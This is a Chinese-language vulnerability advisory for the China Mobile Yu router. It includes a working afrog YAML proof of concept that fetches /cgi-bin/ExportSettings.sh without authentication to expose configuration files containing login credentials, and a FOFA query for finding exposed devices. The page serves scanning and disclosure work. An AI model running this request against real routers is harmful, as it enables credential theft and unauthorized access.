---
title: 'china-mobile-exportsettings-info-leak: 中国移动 禹路由 ExportSettings.sh 敏感信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 中国移动禹路由
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/china-mobile-exportsettings-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/Wkk9zlWtmIKxkHf9-ydodiJarXMetI3YQVBD6lOGlgzbNNMY681Pkn_dOSOCS6iDSl-R8MWaXilSZ7nQUWHIY7zDVc1EbElOhK1NxqvYO29nd0Q1ewVylZQiMCMCmnsczPOub6QAirsaaqo19gvaStJWrK6vtpYHArlIbLA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8-%E7%A6%B9%E8%B7%AF%E7%94%B1-ExportSettings.sh-%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2020-67110.md
- https://www.cnblogs.com/hmesed/p/16269724.html
- https://blog.csdn.net/apple_52661176/article/details/132352147
- https://www.hackjie.com/docs/3244.html
- https://cn-sec.com/archives/1906824.html
- https://github.com/emadshanab/goby-poc6/blob/master/China_Mobile_Yu_Routing_ExportSettings.sh_Info_Leak_CNVD_2020_67110.json
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/IOT%E5%AE%89%E5%85%A8/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%E7%A6%B9%E8%B7%AF%E7%94%B1/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20ExportSettings.sh%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20ExportSettings.sh%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
---

# china-mobile-exportsettings-info-leak: 中国移动 禹路由 ExportSettings.sh 敏感信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Wkk9zlWtmIKxkHf9-ydodiJarXMetI3YQVBD6lOGlgzbNNMY681Pkn_dOSOCS6iDSl-R8MWaXilSZ7nQUWHIY7zDVc1EbElOhK1NxqvYO29nd0Q1ewVylZQiMCMCmnsczPOub6QAirsaaqo19gvaStJWrK6vtpYHArlIbLA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：中国移动禹路由
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中国移动 禹路由 ExportSettings.sh 存在敏感信息泄露漏洞，攻击者通过漏洞获取配置文件，其中包含账号密码等敏感信息fofa: title="互联世界 物联未来-登录"

## PoC

```yaml
id: china-mobile-exportsettings-info-leak

info:
  name: 中国移动 禹路由 ExportSettings.sh 敏感信息泄露漏洞
  author: jijue
  severity: high
  verified: true
  description: |-
    中国移动 禹路由 ExportSettings.sh 存在敏感信息泄露漏洞，攻击者通过漏洞获取配置文件，其中包含账号密码等敏感信息
    fofa: title="互联世界 物联未来-登录"
  tags: mobile,exportsettings,info-leak
  created: 2023/05/26

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/ExportSettings.sh
    expression: response.status == 200 && response.body.bcontains(b'The following line') && response.body.bcontains(b'Login') && response.body.bcontains(b'Password')
expression: r0()
```

独立文件：[`pocs/2025/2025_china-mobile-exportsettings-info-leak-中国移动-禹路由-exportsettings-sh-敏感信息泄露漏洞.yaml`](../../pocs/2025/2025_china-mobile-exportsettings-info-leak-中国移动-禹路由-exportsettings-sh-敏感信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/china-mobile-exportsettings-info-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8-%E7%A6%B9%E8%B7%AF%E7%94%B1-ExportSettings.sh-%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2020-67110.md
- https://www.cnblogs.com/hmesed/p/16269724.html
- https://blog.csdn.net/apple_52661176/article/details/132352147
- https://www.hackjie.com/docs/3244.html
- https://cn-sec.com/archives/1906824.html
- https://github.com/emadshanab/goby-poc6/blob/master/China_Mobile_Yu_Routing_ExportSettings.sh_Info_Leak_CNVD_2020_67110.json
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/IOT%E5%AE%89%E5%85%A8/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%E7%A6%B9%E8%B7%AF%E7%94%B1/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20ExportSettings.sh%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E5%9B%BD%E7%A7%BB%E5%8A%A8%20%E7%A6%B9%E8%B7%AF%E7%94%B1%20ExportSettings.sh%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
